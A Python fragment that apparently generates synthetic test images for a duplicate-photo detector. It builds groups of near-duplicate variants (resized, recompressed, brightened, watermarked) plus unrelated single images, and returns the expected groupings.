        for c in range(3):
            base[..., c] = r.randint(40, 200) + r.randint(-60, 60) * y
        im = Image.fromarray(base.clip(0, 255).astype("uint8"))
        d = ImageDraw.Draw(im)
        for _ in range(12):
            x0, y0 = r.randint(0, w), r.randint(0, h)
            x1, y1 = x0 + r.randint(80, 500), y0 + r.randint(80, 400)
            col = tuple(r.randint(0, 255) for _ in range(3))
            (d.ellipse if r.random() < .5 else d.rectangle)([x0, y0, x1, y1], fill=col)
        return im.filter(ImageFilter.GaussianBlur(2))

    groups = []
    for g in range(6):
        im = scene(1000 + g)
        names = []
        orig = os.path.join(out_dir, f"IMG_{g:04d}.jpg")
        im.save(orig, quality=95)
        names.append(orig)
        variants = [
            ("缩小", lambda x: x.resize((600, 450))),
            ("PNG", None),
            ("重压缩", "q30"),
            ("调亮", lambda x: ImageEnhance.Brightness(x).enhance(1.15)),
            ("加水印", lambda x: _watermark(x)),
        ]
        for k, (label, fn) in enumerate(variants[: 2 + g % 4]):
            p = os.path.join(out_dir, f"IMG_{g:04d}_{label}" + (".png" if label == "PNG" else ".jpg"))
            if fn is None:
                im.save(p)
            elif fn == "q30":
                im.save(p, quality=30)
            else:
                fn(im).save(p, quality=88)
            names.append(p)
        groups.append(sorted(names))
    # 不相关的图（不能被分到任何组）
    singles = []
    for s in range(8):
        p = os.path.join(out_dir, f"单张_{s}.jpg")
        scene(5000 + s).save(p, quality=90)
        singles.append(p)
    # 同一场景但大幅裁剪的图：不算重复（内容不同）
    return {"groups": groups, "singles": singles}


def _watermark(im):
    from PIL import ImageDraw
    im = im.copy()
    d = ImageDraw.Draw(im)
    d.text((im.width - 200, im.height - 60), "@gong 2026", fill=(255, 255, 255))
    return im


_ = io
